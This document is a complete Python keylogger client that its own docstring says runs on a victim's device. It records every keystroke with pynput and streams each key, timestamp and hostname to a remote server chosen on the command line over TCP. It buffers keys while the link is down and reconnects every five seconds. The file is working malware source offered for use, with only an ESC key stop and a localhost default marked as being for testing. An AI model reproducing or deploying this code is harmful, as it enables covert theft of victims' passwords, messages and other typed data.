#!/usr/bin/env python3
"""
Keylogger Client - Runs on victim's device
Captures keyboard input and sends to server
"""

import socket
import json
import time
from datetime import datetime
from pynput import keyboard
import sys
import threading

class KeyloggerClient:
    def __init__(self, server_host='localhost', server_port=9999):
        self.server_host = server_host
        self.server_port = server_port
        self.socket = None
        self.connected = False
        self.buffer = []
        self.buffer_lock = threading.Lock()
        self.session_start = datetime.now()
        
    def connect_to_server(self):
        """Establish connection to the server"""
        try:
            self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.socket.connect((self.server_host, self.server_port))
            self.connected = True
            print(f"[*] Connected to server at {self.server_host}:{self.server_port}")
            
            # Send client info
            client_info = {
                'type': 'client_info',
                'hostname': socket.gethostname(),
                'session_start': self.session_start.isoformat()
            }
            self.send_data(client_info)
            return True
        except Exception as e:
            print(f"[!] Failed to connect to server: {e}")
            return False
    
    def send_data(self, data):
        """Send data to server"""
        if not self.connected or not self.socket:
            return False
        
        try:
            message = json.dumps(data).encode('utf-8')
            # Send message length first
            length = len(message)
            self.socket.sendall(length.to_bytes(4, byteorder='big'))
            # Send message
            self.socket.sendall(message)
            return True
        except Exception as e:
            print(f"[!] Error sending data: {e}")
            self.connected = False
            return False
    
    def send_keystroke(self, key, timestamp):
        """Send individual keystroke to server"""
        keystroke_data = {
            'type': 'keystroke',
            'key': str(key),
            'timestamp': timestamp.isoformat(),
            'hostname': socket.gethostname()
        }
        
        # Try to send immediately, if fails, buffer it
        if not self.send_data(keystroke_data):
            with self.buffer_lock:
                self.buffer.append(keystroke_data)
    
    def flush_buffer(self):
        """Send buffered keystrokes when connection is restored"""
        with self.buffer_lock:
            while self.buffer and self.connected:
                keystroke = self.buffer.pop(0)
                if not self.send_data(keystroke):
                    self.buffer.insert(0, keystroke)
                    break
    
    def on_press(self, key):
        """Callback for key press events"""
        try:
            timestamp = datetime.now()
            self.send_keystroke(key, timestamp)
            
            # Try to flush buffer periodically
            if len(self.buffer) > 0:
                self.flush_buffer()
        except Exception as e:
            print(f"[!] Error processing keystroke: {e}")
    
    def on_release(self, key):
        """Callback for key release events"""
        # Stop listener if ESC is pressed (for testing purposes)
        if key == keyboard.Key.esc:
            return False
    
    def reconnect(self):
        """Attempt to reconnect to server"""
        while not self.connected:
            print("[*] Attempting to reconnect...")
            time.sleep(5)
            self.connect_to_server()
    
    def start_logging(self):
        """Start the keylogger"""
        print("[*] Starting keylogger...")
        print("[*] Press ESC to stop (for testing)")
        
        # Start listener in a separate thread
        listener = keyboard.Listener(
            on_press=self.on_press,
            on_release=self.on_release
        )
        listener.start()
        
        # Keep connection alive and handle reconnection
        try:
            while True:
                if not self.connected:
                    self.reconnect()
                else:
                    self.flush_buffer()
                    time.sleep(1)
        except KeyboardInterrupt:
            print("\n[*] Stopping keylogger...")
            listener.stop()
            if self.socket:
                self.socket.close()

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description='Keylogger Client')
    parser.add_argument('--host', default='localhost', help='Server hostname (default: localhost)')
    parser.add_argument('--port', type=int, default=9999, help='Server port (default: 9999)')
    
    args = parser.parse_args()
    
    client = KeyloggerClient(server_host=args.host, server_port=args.port)
    
    if client.connect_to_server():
        client.start_logging()
    else:
        print("[!] Could not connect to server. Exiting.")
        sys.exit(1)

if __name__ == '__main__':
    main()

